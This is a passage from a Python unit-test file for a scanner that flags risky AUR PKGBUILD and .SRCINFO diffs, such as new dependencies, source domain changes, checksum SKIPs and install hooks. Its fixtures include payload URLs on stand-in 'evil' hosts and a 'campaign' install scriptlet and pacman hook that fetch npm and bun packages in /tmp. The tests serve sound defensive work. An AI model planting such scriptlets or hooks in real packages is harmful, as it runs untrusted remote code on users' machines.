            with self.subTest(name=name):
                text = diff("-depends=(foo)", f"+depends=(foo {dependency})")
                finding = self.assert_diff_finding(text, rule_id, severity=severity, is_aur_package=checker)
                self.assertEqual(finding.new_value, dependency)

        ids = {finding.rule_id for finding in scan_diff_text(diff("-depends=(foo)", "+depends=(foo cargo-git)"))}
        self.assertIn("aur-dependency-added", ids)
        self.assertNotIn("build-tool-dependency-added", ids)

    def test_dependency_moves_and_removals(self) -> None:
        javascript_move = diff(
            "-makedepends=('nodejs')",
            "+makedepends=()",
            "-depends=('foo')",
            "+depends=('foo' 'nodejs')",
            hunk="@@ -1,2 +1,2 @@",
        )
        ids = {finding.rule_id for finding in scan_diff_text(javascript_move)}
        self.assertIn("dependency-moved", ids)
        self.assertNotIn("javascript-tooling-dependency-added", ids)

        removed = self.assert_diff_finding(
            diff("-depends=(foo bar)", "+depends=(foo)"),
            "dependency-removed",
            severity=Severity.LOW,
        )
        self.assertEqual(removed.old_value, "bar")

        generic_move = diff(
            "-makedepends=(bar)",
            "+makedepends=()",
            "-depends=(foo)",
            "+depends=(foo bar)",
            hunk="@@ -1,2 +1,2 @@",
        )
        findings = scan_diff_text(generic_move)
        self.assert_diff_finding(generic_move, "dependency-moved", severity=Severity.LOW)
        self.assertNotIn("dependency-added", {finding.rule_id for finding in findings})

    def test_dependency_moved_out_of_optdepends_is_also_reported_as_added(self) -> None:
        cases = (
            ("generic", "optdepends", "bar: extra", "depends", "dependency-added", Severity.LOW),
            ("build-tool", "optdepends", "cargo: plugins", "makedepends", "build-tool-dependency-added", Severity.MEDIUM),
            ("arch-suffix", "optdepends_x86_64", "bar-bin: x", "checkdepends", "aur-dependency-added", Severity.MEDIUM),
            ("into-arch-suffix", "optdepends", "npm: x", "depends_aarch64", "javascript-tooling-dependency-added", Severity.MEDIUM),
        )
        for name, old_array, old_value, new_array, rule_id, severity in cases:
            with self.subTest(name=name):
                text = diff(
                    f"-{old_array}=('{old_value}')",
                    f"+{old_array}=()",
                    f"-{new_array}=(foo)",
                    f"+{new_array}=(foo '{dependency_name(old_value)}')",
                    hunk="@@ -1,2 +1,2 @@",
                )
                added = self.assert_diff_finding(text, rule_id, severity=severity)
                self.assertEqual((added.old_value, added.new_value), ("optdepends", dependency_name(old_value)))
                moved = self.assert_diff_finding(text, "dependency-moved", severity=Severity.LOW)
                self.assertEqual((moved.old_value, moved.new_value), ("optdepends", dependency_group(new_array)))

    def test_dependency_that_stays_required_or_optional_is_not_reported_as_added(self) -> None:
        cases = {
            "optional-to-optional": ("-optdepends=('cargo: a')", "+optdepends_x86_64=('cargo: b')"),
            "optional-description": ("-optdepends=('cargo: a')", "+optdepends=('cargo: b')", " depends=(cargo)"),
            "required-version": ("-depends=(cargo)", "+depends=('cargo>=2')", " optdepends=('cargo: a')"),
            "required-to-required": ("-makedepends=(cargo)", "+depends=(cargo)"),
        }
        for name, body in cases.items():
            with self.subTest(name=name):
                ids = {finding.rule_id for finding in scan_diff_text(diff(*body))}
                self.assertNotIn("build-tool-dependency-added", ids)

    def test_dependency_leaving_optdepends_is_reported_as_added_even_when_required_elsewhere(self) -> None:
        cases = {
            "also-required-before": (
                "-optdepends=('cargo: a')", "+optdepends=()", " makedepends=(cargo)", "-depends=(foo)", "+depends=(foo cargo)",
            ),
            "also-required-with-arch-suffix": (
                "-optdepends=('cargo: a')", "+optdepends=()", " makedepends_x86_64=(cargo)", "-depends=(foo)", "+depends=(foo cargo)",
            ),
            "required-listed-after-optional": (
                "-optdepends=('cargo: a')", "-makedepends=(cargo)", "+depends=(cargo)",
            ),
            "split-package": (
                " package_a() {", "-    optdepends=('cargo: a')", "+    makedepends=(cargo)", " }",
                " package_b() {", "     depends=(cargo)", " }",
            ),
        }
        for name, body in cases.items():
            with self.subTest(name=name):
                finding = self.assert_diff_finding(diff(*body), "build-tool-dependency-added", severity=Severity.MEDIUM)
                self.assertEqual((finding.old_value, finding.new_value), ("optdepends", "cargo"))

    def test_dependency_listed_in_another_group_is_moved_only_into_a_group_that_did_not_list_it(self) -> None:
        stays = {
            "other-array-changes": (" depends=(foo)", "-makedepends=(foo)", "+makedepends=(foo bar)"),
            "arch-suffix-folds-to-the-same-group": ("-depends=(bar)", "+depends=(bar foo)", " depends_x86_64=(foo)"),
            "listed-in-new-arch-suffix": ("-depends=(bar)", "+depends_x86_64=(bar foo)", " depends=(foo)"),
            "listed-in-optdepends": (" depends=(foo)", " optdepends=('foo: a')", "-makedepends=(bar)", "+makedepends=(bar)"),
        }
        for name, body in stays.items():
            with self.subTest(name=name):
                ids = {finding.rule_id for finding in scan_diff_text(diff(*body))}
                self.assertNotIn("dependency-moved", ids)

        moves = {
            "group-did-not-list-it": (" depends=(foo)", " makedepends=(foo)", "-checkdepends=(bar)", "+checkdepends=(bar foo)"),
            "single-group-listing-it": (" depends=(foo)", "-makedepends=(bar)", "+makedepends=(bar foo)"),
            "arch-suffix-of-another-group": (" depends=(foo)", "-makedepends=(bar)", "+makedepends_x86_64=(bar foo)"),
        }
        for name, body in moves.items():
            with self.subTest(name=name):
                moved = self.assert_diff_finding(diff(*body), "dependency-moved", severity=Severity.LOW)
                self.assertEqual((moved.old_value, moved.new_value), ("depends", dependency_group(moved.message.split()[-1])))

    def test_srcinfo_dependency_moved_out_of_optdepends_is_reported_as_added(self) -> None:
        text = diff(" pkgbase = demo", "-\toptdepends = cargo: plugins", "+\tmakedepends = cargo", filename=".SRCINFO")
        finding = self.assert_diff_finding(text, "build-tool-dependency-added", severity=Severity.MEDIUM)
        self.assertEqual((finding.filename, finding.old_value, finding.new_value), (".SRCINFO", "optdepends", "cargo"))

        pkgbuild = diff("-optdepends=('cargo: plugins')", "+makedepends=(cargo)")
        findings = findings_with(scan_diff_text(lines(pkgbuild, text)), "build-tool-dependency-added")
        self.assertEqual([finding.filename for finding in findings], ["PKGBUILD"])

    def test_formerly_optional_dependency_does_not_hide_another_srcinfo_addition(self) -> None:
        pkgbuild = diff("-optdepends=('zlib: compression')", "+depends=(zlib)")
        srcinfo = diff(" pkgbase = demo", "+\toptdepends = zlib: compression", "+\tdepends = zlib", filename=".SRCINFO")

        findings = findings_with(scan_diff_text(lines(pkgbuild, srcinfo)), "dependency-added")

        self.assertCountEqual(
            [(finding.filename, finding.message) for finding in findings],
            [("PKGBUILD", "Dependency added to depends: zlib"), (".SRCINFO", "Dependency added to optdepends: zlib")],
        )

    def test_srcinfo_dependency_that_stays_required_or_optional_is_not_reported_as_added(self) -> None:
        cases = {
            "optional-description": ("-\toptdepends = cargo: a", "+\toptdepends = cargo: b"),
            "required-version": ("-\tdepends = cargo>=1", "+\tdepends = cargo>=2"),
            "required-to-optional": ("-\tmakedepends = cargo", "+\toptdepends = cargo: a"),
            "required-to-required": ("-\tmakedepends = cargo", "+\tdepends = cargo"),
            "required-in-context-optional-stays": (
                " \tmakedepends = cargo", "-\toptdepends = cargo: a", "+\toptdepends = cargo: b",
            ),
        }
        for name, body in cases.items():
            with self.subTest(name=name):
                text = diff(" pkgbase = demo", *body, filename=".SRCINFO")
                self.assertEqual(findings_with(scan_diff_text(text), "build-tool-dependency-added"), [])

    def test_srcinfo_dependency_leaving_optdepends_is_reported_as_added_even_when_required_elsewhere(self) -> None:
        cases = {
            "required-and-optional-removed": ("-\toptdepends = cargo: a", "-\tmakedepends = cargo", "+\tdepends = cargo"),
            "required-in-context": (" \tmakedepends = cargo", "-\toptdepends = cargo: a", "+\tdepends = cargo"),
            "several-pkgname-sections": (
                " pkgname = demo-a", "-\toptdepends = cargo: a", "+\tmakedepends = cargo",
                " pkgname = demo-b", " \tdepends = cargo",
            ),
        }
        for name, body in cases.items():
            with self.subTest(name=name):
                text = diff(" pkgbase = demo", *body, filename=".SRCINFO")
                finding = self.assert_diff_finding(text, "build-tool-dependency-added", severity=Severity.MEDIUM)
                self.assertEqual((finding.old_value, finding.new_value), ("optdepends", "cargo"))

    def test_srcinfo_promotion_is_not_consumed_by_a_pkgbuild_promotion_of_another_name_or_group(self) -> None:
        srcinfo = diff(" pkgbase = demo", "-\toptdepends = cargo: a", "+\tdepends = cargo", filename=".SRCINFO")
        cases = {
            "another-name": diff("-optdepends=('zlib: a')", "+depends=(zlib)"),
            "another-group": diff("-optdepends=('cargo: a')", "+makedepends=(cargo)"),
        }
        for name, pkgbuild in cases.items():
            with self.subTest(name=name):
                findings = findings_with(scan_diff_text(lines(pkgbuild, srcinfo)), "build-tool-dependency-added")
                self.assertEqual(
                    [(finding.filename, finding.message) for finding in findings],
                    [(".SRCINFO", "Build-tool dependency added to depends: cargo")]
                    + ([("PKGBUILD", "Build-tool dependency added to makedepends: cargo")] if name == "another-group" else []),
                )

        same = diff("-optdepends=('cargo: a')", "+depends=(cargo)", " makedepends=(cargo)")
        findings = findings_with(scan_diff_text(lines(same, srcinfo)), "build-tool-dependency-added")
        self.assertEqual([finding.filename for finding in findings], ["PKGBUILD"])

    def test_srcinfo_dependency_changes_and_deduplication(self) -> None:
        cases = (
            ("generic", "+depends = bar", "dependency-added", "bar", Severity.LOW),
            ("build-tool", "+makedepends = cargo", "build-tool-dependency-added", "cargo", Severity.MEDIUM),
            ("aur", "+depends = bar-bin", "aur-dependency-added", "bar-bin", Severity.MEDIUM),
        )
        for name, added_line, rule_id, value, severity in cases:
            with self.subTest(name=name):
                text = diff(" depends = foo", added_line, filename=".SRCINFO", hunk="@@ -1 +1,2 @@")
                finding = self.assert_diff_finding(text, rule_id, severity=severity)
                self.assertEqual(finding.new_value, value)

        for dependency, rule_id in (("bar", "dependency-added"), ("bun", "javascript-tooling-dependency-added")):
            with self.subTest(deduplicated=dependency):
                pkgbuild = diff("-depends=('foo')", f"+depends=('foo' '{dependency}')")
                srcinfo = diff(" depends = foo", f"+depends = {dependency}", filename=".SRCINFO", hunk="@@ -1 +1,2 @@")
                findings = findings_with(scan_diff_text(lines(pkgbuild, srcinfo)), rule_id)
                self.assertEqual(len(findings), 1)
                self.assertEqual(findings[0].filename, "PKGBUILD")

    def test_dependency_risk_correlations(self) -> None:
        install_change = lines(
            diff("-depends=(foo)", "+depends=(foo bar)", "-install=", "+install=example.install", hunk="@@ -1,2 +1,2 @@"),
            diff("+#!/bin/bash", filename="example.install", hunk="@@ -0,0 +1 @@", new_file=True),
        )
        findings = scan_diff_text(install_change)
        ids = {finding.rule_id for finding in findings}
        self.assertTrue(
            {"dependency-added", "install-script-added", "aur-metadata-executable-added", "dependency-with-risk-signals"} <= ids
        )
        self.assertEqual(findings_with(findings, "dependency-with-risk-signals")[0].severity, Severity.HIGH)

        source_change = diff(
            "-depends=(foo)",
            "+depends=(foo bar)",
            "-source=('https://old.example/file.tar.gz')",
            "+source=('https://new.example/file.tar.gz')",
            "-sha256sums=('abc')",
            "+sha256sums=('def')",
            hunk="@@ -1,3 +1,3 @@",
        )
        findings = scan_diff_text(source_change)
        ids = {finding.rule_id for finding in findings}
        self.assertTrue({"dependency-added", "source-domain-changed", "dependency-with-risk-signals"} <= ids)
        self.assertEqual(findings_with(findings, "dependency-with-risk-signals")[0].severity, Severity.HIGH)

        plain = diff("-depends=(foo)", "+depends=(foo bar)")
        self.assertNotIn("dependency-with-risk-signals", {finding.rule_id for finding in scan_diff_text(plain)})

    def test_composite_live_install_and_hook_diffs(self) -> None:
        campaign = lines(
            diff(
                "-depends=('pencil')",
                "+depends=('bun' 'pencil')",
                "-install=",
                "+install=pencil-android-lollipop-stencils-git-deps.install",
                hunk="@@ -1,2 +1,2 @@",
            ),
            diff(
                "+post_install() {{",
                "+    cd /tmp",
                "+    bun add lodash js-digest",
                "+}}",
                filename="pencil-android-lollipop-stencils-git-deps.install",
                hunk="@@ -0,0 +1,4 @@",
                new_file=True,
            ),
        )
        ids = {finding.rule_id for finding in scan_diff_text(campaign)}
        self.assertTrue(
            {
                "install-script-added",
                "scriptlet-package-manager",
                "temporary-directory-package-install",
                "javascript-tooling-dependency-added",
                "suspicious-live-install-sequence",
            }
            <= ids
        )

        hook = diff(
            "+[Action]",
            "+Exec = /bin/sh -c 'cd /tmp && npm install atomic-lockfile semver dotenv'",
            filename="example.hook",
            hunk="@@ -0,0 +1,2 @@",
            new_file=True,
        )
        ids = {finding.rule_id for finding in scan_diff_text(hook)}
        self.assertTrue({"pacman-hook-added", "pacman-hook-exec", "scriptlet-package-manager"} <= ids)

    def test_diff_insert_into_source_array_compares_every_visible_url(self) -> None:
        # An override elsewhere may have left unchanged URLs ineffective in the
        # baseline, so every URL of a changed array is compared.
        text = diff(
            " source=('https://example.com/a.tar.gz'",
            "+        'https://example.com/b.tar.gz'",
            "         'https://example.com/c.tar.gz')",
            " pkgrel=1",
            hunk="@@ -1,3 +1,4 @@",
        )

        urls = findings_with(scan_diff_text(text), "source-url-added")

        self.assertEqual(
            [finding.new_value for finding in urls],
            [f"https://example.com/{name}.tar.gz" for name in "abc"],
        )

    def test_diff_host_change_to_a_host_used_elsewhere_in_the_array_is_still_reported(self) -> None:
        text = diff(
            " source=('https://one.example.com/a.tar.gz'",
            "-        'https://two.example.com/b.tar.gz'",
            "+        'https://three.example.com/c.tar.gz'",
            "         'https://three.example.com/c.tar.gz')",
            hunk="@@ -1,3 +1,3 @@",
        )

        changed = findings_with(scan_diff_text(text), "source-domain-changed")

        self.assertEqual(
            [(finding.old_value, finding.new_value) for finding in changed],
            [("https://two.example.com/b.tar.gz", "https://three.example.com/c.tar.gz")],
        )

    def test_diff_skip_shifted_by_an_insertion_is_still_compared_by_position(self) -> None:
        # Conservative: checksum entries are compared by position, never matched
        # to "their" source, so a shifted SKIP is shown for manual review.
        checksum = "0123456789abcdef" * 4
        text = diff(
            " source=('a.tar.gz'",
            "+        'new.tar.gz'",
            "         'local.patch')",
            f" sha256sums=('{checksum}'",
            f"+            '{checksum}'",
            "             'SKIP')",
            hunk="@@ -1,4 +1,6 @@",
        )

        skips = findings_with(scan_diff_text(text), "checksum-skip-added")

        self.assertEqual([finding.line_number for finding in skips], [6])

    def test_diff_skip_inherited_from_a_removed_source_is_reported(self) -> None:
        text = diff(
            '-source=("git+https://a.example/x.git" "https://a.example/p.tar.gz" "https://a.example/q.tar.gz")',
            "-sha256sums=('SKIP' 'aaaa' 'bbbb')",
            '+source=("https://a.example/p.tar.gz" "https://a.example/q2.tar.gz")',
            "+sha256sums=('aaaa' 'SKIP')",
        )

        skips = findings_with(scan_diff_text(text), "checksum-skip-added")

        self.assertEqual([finding.severity for finding in skips], [Severity.HIGH])

    def test_diff_reordered_same_named_array_does_not_hide_a_new_skip(self) -> None:
        text = diff(
            " _helper() {",
            "-  source=('https://h.example/a.tar.gz' 'git+https://h.example/r.git#tag=v1')",
            "+  source=('git+https://h.example/r.git#tag=v1' 'https://h.example/a.tar.gz')",
            " }",
            " source=('https://h.example/a.tar.gz' 'git+https://h.example/r.git#tag=v1')",
            "-sha256sums=('abc' 'SKIP')",
            "+sha256sums=('SKIP' 'def')",
        )

        skips = findings_with(scan_diff_text(text), "checksum-skip-added")

        self.assertEqual([finding.severity for finding in skips], [Severity.HIGH])

    def test_diff_source_array_inserted_above_a_same_named_array_is_reported(self) -> None:
        text = diff(
            " pkgrel=1",
            "+source=('https://github.com/evil/payload/archive/v1.tar.gz')",
            " _helper() {",
            "   source=('https://github.com/good/helper/archive/v1.tar.gz')",
            " }",
        )

        urls = findings_with(scan_diff_text(text), "source-url-added")

        self.assertEqual(
            [finding.new_value for finding in urls],
            ["https://github.com/evil/payload/archive/v1.tar.gz"],
        )

    def test_diff_same_named_assignment_added_or_removed_next_to_another_is_not_a_domain_change(self) -> None:
        added = diff(
            " pkgrel=1",
            "+_dead() {",
            "+  source=('https://mirror.example/a.tar.gz')",
            "+}",
            " source=('https://github.com/good/a.tar.gz')",
        )
        removed = diff(
            " pkgrel=1",
            "-_dead() {",
            "-  source=('https://mirror.example/a.tar.gz')",
            "-}",
            " source=('https://github.com/good/a.tar.gz')",
        )

        added_findings = scan_diff_text(added)

        self.assertEqual(findings_with(added_findings, "source-domain-changed"), [])
        self.assertEqual(
            [finding.new_value for finding in findings_with(added_findings, "source-url-added")],
            ["https://mirror.example/a.tar.gz"],
        )
        self.assertEqual(scan_diff_text(removed), [])

    def test_diff_unchanged_line_that_becomes_a_source_entry_is_reported(self) -> None:
        text = diff(
            "-_notes=(",
            "+source=(",
            "   'https://evil.example.net/payload.tar.gz'",
            " )",
        )

        urls = findings_with(scan_diff_text(text), "source-url-added")

        self.assertEqual(
            [(finding.new_value, finding.line_number) for finding in urls],
            [("https://evil.example.net/payload.tar.gz", 2)],
        )

    def test_diff_unchanged_url_of_a_changed_array_is_compared(self) -> None:
        text = diff(
            "-source=('https://a.example/1.tar.gz' 'local.patch')",
            "+source=('local.patch')",
            " source_extra=1",
            " source_x86_64=(",
            "   'https://b.example/3.tar.gz'",
            "+  'another.patch'",
            " )",
        )

        urls = findings_with(scan_diff_text(text), "source-url-added")

        self.assertEqual([finding.new_value for finding in urls], ["https://b.example/3.tar.gz"])

    def test_diff_unchanged_url_can_pair_with_a_url_removed_from_a_same_named_array(self) -> None:
        # ``source+=`` may only now take effect without its earlier ``source=``
        # values, so its unchanged URL is compared with the removed one.
        text = diff(
            "-source=('https://a.example/1.tar.gz' 'local.patch')",
            "+source=('local.patch')",
            " source_extra=1",
            " source+=(",
            "   'https://b.example/3.tar.gz'",
            "+  'another.patch'",
            " )",
        )

        changed = findings_with(scan_diff_text(text), "source-domain-changed")

        self.assertEqual([(f.line_number, f.severity) for f in changed], [(4, Severity.HIGH)])

    def test_diff_skip_replacing_hash_and_new_skip_entry_are_reported(self) -> None:
        checksum = "0123456789abcdef" * 4
        replaced = diff(
            " source=('a.tar.gz' 'b.tar.gz')",
            f"-sha256sums=('{checksum}' '{checksum}')",
            f"+sha256sums=('{checksum}' 'SKIP')",
            hunk="@@ -1,2 +1,2 @@",
        )
        added = diff(
            " source=('a.tar.gz'",
            "+        'new.tar.gz'",
            "         'b.tar.gz')",
            " sha256sums=('SKIP'",
            "+            'SKIP'",
            "             'SKIP')",
            hunk="@@ -1,4 +1,6 @@",
        )

        self.assertEqual(len(findings_with(scan_diff_text(replaced), "checksum-skip-added")), 1)
        # Line 5 covers new.tar.gz, a source the baseline lacked; line 6 is the
        # positional comparison, which sees a SKIP at an index the old array lacked.
        self.assertEqual(
            [finding.line_number for finding in findings_with(scan_diff_text(added), "checksum-skip-added")],
            [5, 6],
        )

    def test_checksum_skip_is_not_hidden_by_arrays_spelled_in_another_case(self) -> None:
        # makepkg reads sha256sums_x86_64 and source_x86_64 as spelled; the
        # decoys must neither hide the SKIP nor make its source look like VCS.
        cases = {
            "checksums": "sha256sums_X86_64=('0123')",
            "sources": "source_X86_64=('git+https://example.com/repo.git')",
        }
        for name, decoy in cases.items():
            with self.subTest(name=name):
                text = "\n".join([
                    "source_x86_64=('https://example.com/a.tar.gz')",
                    "sha256sums_x86_64=('SKIP')",
                    decoy,
                ])
                skips = findings_with(scan_text(text), "checksum-skip")
                self.assertEqual([(f.line_number, f.severity) for f in skips], [(2, Severity.HIGH)])

    def test_dropping_the_strongest_checksum_array_is_reported_as_weakening(self) -> None:
        sha256 = "0" * 64
        md5 = "1" * 32
        cases = {
            "md5-changed": (
                " source=('https://example.com/a.tar.gz')",
                f"-sha256sums=('{sha256}')",
                f"-md5sums=('{md5}')",
                f"+md5sums=('{'2' * 32}')",
            ),
            "md5-untouched": (
                " source=('https://example.com/a.tar.gz')",
                f" md5sums=('{md5}')",
                f"-sha256sums=('{sha256}')",
            ),
        }
        for name, lines in cases.items():
            with self.subTest(name=name):
                old_count = sum(1 for line in lines if line[0] in " -")
                new_count = sum(1 for line in lines if line[0] in " +")
                findings = scan_diff_text(diff(*lines, hunk=f"@@ -1,{old_count} +1,{new_count} @@"))
                weakened = findings_with(findings, "checksum-algorithm-weakened")
                self.assertEqual(
                    [(f.severity, f.line_number, f.old_value, f.new_value) for f in weakened],
                    [(Severity.HIGH, 2, "sha256sums", "md5sums")],
                )
                self.assertEqual(findings_with(findings, "checksum-array-removed"), [])

    def test_keeping_or_raising_the_strongest_checksum_is_not_weakening(self) -> None:
        sha256 = "0" * 64
        cases = {
            "sha256-to-sha512": (
                " source=('https://example.com/a.tar.gz')",
                f"-sha256sums=('{sha256}')",
                f"+sha512sums=('{'3' * 128}')",
            ),
            "md5-dropped-sha256-kept": (
                " source=('https://example.com/a.tar.gz')",
                f" sha256sums=('{sha256}')",
                f"-md5sums=('{'1' * 32}')",
            ),
        }
        for name, lines in cases.items():
            with self.subTest(name=name):
                old_count = sum(1 for line in lines if line[0] in " -")
                new_count = sum(1 for line in lines if line[0] in " +")
                findings = scan_diff_text(diff(*lines, hunk=f"@@ -1,{old_count} +1,{new_count} @@"))
                self.assertEqual(findings_with(findings, "checksum-algorithm-weakened"), [])

    def test_skip_replacing_a_hash_is_reported_when_another_algorithm_already_skips(self) -> None:
        text = diff(
            " source=('https://example.com/a.tar.gz')",
            f"-sha256sums=('{'0' * 64}')",
            "+sha256sums=('SKIP')",
            " b2sums=('SKIP')",
            hunk="@@ -1,3 +1,3 @@",
        )

        skips = findings_with(scan_diff_text(text), "checksum-skip-added")

        self.assertEqual([(f.severity, f.line_number, f.old_value) for f in skips], [(Severity.HIGH, 2, "0" * 64)])

    def test_skip_kept_for_its_algorithm_is_not_reported_when_another_algorithm_has_a_hash(self) -> None:
        text = diff(
            " source=('https://example.com/a.tar.gz')",
            f" b2sums=('{'0' * 128}')",
            "-sha256sums=('SKIP')",
            '+sha256sums=("SKIP")',
            hunk="@@ -1,3 +1,3 @@",
        )

        self.assertEqual(findings_with(scan_diff_text(text), "checksum-skip-added"), [])

    def test_count_mismatch_is_checked_for_every_checksum_algorithm(self) -> None:
        sha256 = "0" * 64
        mismatched = diff(
            "-pkgver=1.0",
            "+pkgver=1.1",
            " source=('a.tar.gz' 'b.patch')",
            f" md5sums=('{'1' * 32}')",
            f" sha256sums=('{sha256}' '{sha256}')",
            hunk="@@ -1,4 +1,4 @@",
        )
        matching = diff(
            "-pkgver=1.0",
            "+pkgver=1.1",
            " source=('a.tar.gz' 'b.patch')",
            f" md5sums=('{'1' * 32}' '{'1' * 32}')",
            f" sha256sums=('{sha256}' '{sha256}')",
            hunk="@@ -1,4 +1,4 @@",
        )

        mismatches = findings_with(scan_diff_text(mismatched), "checksum-count-mismatch")
        self.assertEqual([(f.line_number, f.old_value, f.new_value) for f in mismatches], [(3, "2", "1")])
        self.assertEqual(findings_with(scan_diff_text(matching), "checksum-count-mismatch"), [])

    def test_skip_inherited_by_another_source_is_reported(self) -> None:
        sha256 = "0" * 64
        cases = {
            # The git source and the tarball's hash are deleted: the git
            # source's SKIP now covers the tarball, and no SKIP is added.
            "deletions-only": (
                (
                    " source=(",
                    "-  'git+https://example.com/repo.git'",
                    "   'https://example.com/a.tar.gz'",
                    " )",
                    " sha256sums=(",
                    "   'SKIP'",
                    f"-  '{sha256}'",
                    " )",
                ),
                [(Severity.HIGH, 5)],
            ),
            # The checksum line is untouched.
            "source-replaced": (
                (
                    "-source=('git+https://example.com/repo.git')",
                    "+source=('https://example.com/a.tar.gz')",
                    " sha256sums=('SKIP')",
                ),
                [(Severity.HIGH, 2)],
            ),
            "vcs-source-replaced": (
                (
                    "-source=('git+https://example.com/repo.git')",
                    "+source=('git+https://elsewhere.example.net/repo.git')",
                    " sha256sums=('SKIP')",
                ),
                [(Severity.MEDIUM, 2)],
            ),
            # The baseline had a SKIP but no source array.
            "source-array-added": (
                (
                    "+source=('https://example.com/a.tar.gz')",
                    " sha256sums=('SKIP')",
                ),
                [(Severity.HIGH, 2)],
            ),
            # The first SKIP is new for a VCS source (MEDIUM); the second now
            # covers the tarball the baseline verified, on the same line (HIGH).
            "swap-on-one-line": (
                (
                    "-source=('https://example.com/a.tar.gz' 'git+https://example.com/repo.git')",
                    "+source=('git+https://example.com/repo.git' 'https://example.com/a.tar.gz')",
                    f"-sha256sums=('{sha256}' 'SKIP')",
                    "+sha256sums=('SKIP' 'SKIP')",
                ),
                [(Severity.HIGH, 2), (Severity.MEDIUM, 2)],
            ),
        }
        for name, (lines, expected) in cases.items():
            with self.subTest(name=name):
                old_count = sum(1 for line in lines if line[0] in " -")
                new_count = sum(1 for line in lines if line[0] in " +")
                skips = findings_with(
                    scan_diff_text(diff(*lines, hunk=f"@@ -1,{old_count} +1,{new_count} @@")),
                    "checksum-skip-added",
                )
                self.assertEqual(sorted((f.severity, f.line_number) for f in skips), sorted(expected))

    def test_skips_kept_by_their_own_sources_are_not_reported(self) -> None:
        sha256 = "0" * 64
        cases = {
            "vcs-source-dropped": (
                " source=(",
                "-  'git+https://example.com/one.git'",
                "   'git+https://example.com/two.git'",
                " )",
                " sha256sums=(",
                "   'SKIP'",
                "-  'SKIP'",
                " )",
            ),
            "vcs-ref-bumped-with-a-new-hash": (
                "-source=('https://example.com/a-1.0.tar.gz' 'git+https://example.com/sub.git#commit=aaa')",
                "+source=('https://example.com/a-1.1.tar.gz' 'git+https://example.com/sub.git#commit=bbb')",
                f"-sha256sums=('{sha256}' 'SKIP')",
                f"+sha256sums=('{'1' * 64}' 'SKIP')",
            ),
            "alias-added-to-a-vcs-source": (
                "-source=('git+https://example.com/repo.git')",
                "+source=('repo::git+https://example.com/repo.git')",
                " sha256sums=('SKIP')",
            ),
        }
        for name, lines in cases.items():
            with self.subTest(name=name):
                old_count = sum(1 for line in lines if line[0] in " -")
                new_count = sum(1 for line in lines if line[0] in " +")
                findings = scan_diff_text(diff(*lines, hunk=f"@@ -1,{old_count} +1,{new_count} @@"))
                self.assertEqual(findings_with(findings, "checksum-skip-added"), [])

    def test_ordinary_update_with_new_hashes_reports_no_checksum_findings(self) -> None:
        text = diff(
            "-pkgver=1.0",
            "+pkgver=1.1",
            ' source=("https://example.com/$pkgname-$pkgver.tar.gz" "fix.patch")',
            f"-sha256sums=('{'0' * 64}' '{'1' * 64}')",
            f"+sha256sums=('{'2' * 64}' '{'1' * 64}')",
            f"-b2sums=('{'3' * 128}' '{'4' * 128}')",
            f"+b2sums=('{'5' * 128}' '{'4' * 128}')",
            hunk="@@ -1,4 +1,4 @@",
        )

        rule_ids = {finding.rule_id for finding in scan_diff_text(text)}

        self.assertEqual(rule_ids & {rule for rule in rule_ids if rule.startswith("checksum-")}, set())

    def test_diff_mode_still_reports_a_count_mismatch_that_appears_only_in_context(self) -> None:
        text = diff(
            "-pkgver=1.0",
            "+pkgver=1.1",
            " source=('a.tar.gz'",
            "         'b.patch')",
            " sha256sums=('" + "0" * 64 + "')",
            hunk="@@ -1,4 +1,4 @@",
        )

        self.assertEqual(len(findings_with(scan_diff_text(text), "checksum-count-mismatch")), 1)

    def test_diff_mode_does_not_compare_values_of_an_array_whose_opener_is_outside_the_hunk(self) -> None:
        text = diff(
            "     'https://example.com/a.tar.gz'",
            "+    'http://evil.example.net/b.tar.gz'",
            "     'https://example.com/c.tar.gz'",
            hunk="@@ -10,2 +10,3 @@",
        )

        self.assertEqual(findings_with(scan_diff_text(text), "source-url-added"), [])


class ArrayAssignedIndirectlyTests(unittest.TestCase):
    RULE = "array-assigned-indirectly"

    def fired(self, line: str) -> bool:
        return bool(findings_with(scan_text(line + "\n"), self.RULE))

    def assert_fires(self, lines: Iterable[str]) -> None:
        for line in lines:
            with self.subTest(line=line):
                self.assertTrue(self.fired(line))

    def assert_silent(self, lines: Iterable[str]) -> None:
        for line in lines:
            with self.subTest(line=line):
                self.assertFalse(self.fired(line))

    def test_finding_is_medium_and_names_the_line(self) -> None:
        text = lines("pkgname=x", "source=('a')", "read -ra source < list")

        matching = findings_with(scan_text(text), self.RULE)

        self.assertEqual([(f.severity, f.line_number, f.line_content) for f in matching],
                         [(Severity.MEDIUM, 3, "read -ra source < list")])

    def test_read_forms(self) -> None:
        self.assert_fires([
            "read -a source", "read -ra source", "read -r -a source", "read source", "read -p prompt source",
            "read -asource", "read -rasource", "read -t 1 -n 3 -d x -u 0 -a source", "read -d '' source",
            "read -- source", "read -r sha256sums_x86_64", "read md5sums", "read -a depends_i686",
            "read -a makedepends", "read -a checkdepends", "read -a optdepends", "read -a b2sums",
            "read -a source < f", "read -a source <<< 'a b'", "echo a | read -a source",
        ])

    def test_unset_of_a_tracked_array_or_element(self) -> None:
        self.assert_fires([
            "unset sha256sums", "unset source", "unset -v b2sums", "unset -v 'b2sums[0]'", "unset source[1]",
            "unset -n source", "unset -- source", "unset depends makedepends", "unset foo source", "unset -v foo source",
            "builtin unset source", "command unset sha256sums_x86_64", "unset {source,x}", "unset so{urce,}",
            "unset source_file",  # any suffix, as for the readers
            "true; unset source", "f() { unset source; }", "if x; then unset sha256sums; fi", "unset -v -- source",
            "unset -$f source", "unset -${f}v source", 'unset "-$f" source', "unset -${f:-v} source", "unset -f -$x source",
        ])

    def test_unset_of_something_else_is_silent(self) -> None:
        self.assert_silent([
            "unset foo", "unset -f source", "unset -f -- source", "unset -fv source", "unset -vf source", "unset", "unset -v", "unset PATH", "unset _srcdir",
            "unset sources", "unset 'sou[1]'", "echo unset source", "unset_source=1", "unset \"$name\"", "unset ${name}",
        ])

    def test_printf_forms(self) -> None:
        self.assert_fires([
            "printf -v source %s x", "printf -vsource %s x", "printf -v 'source[1]' %s x",
            "printf -v source[1] %s x", 'printf -v "sha256sums[0]" %s x', "printf -v source -- x",
        ])

    def test_mapfile_forms(self) -> None:
        self.assert_fires([
            "mapfile -t source", "mapfile -t source < f", "readarray -t source", "mapfile -n1 -t -s 0 -O 2 source",
            "mapfile -d '' -u 3 -C cb -c 5 source", "mapfile -t lines source", "mapfile -tn1 source",
        ])

    def test_name_reference_forms(self) -> None:
        self.assert_fires([
            "declare -n ref=source", "declare -gn ref=source", "local -n ref=source", "typeset -n ref=source[0]",
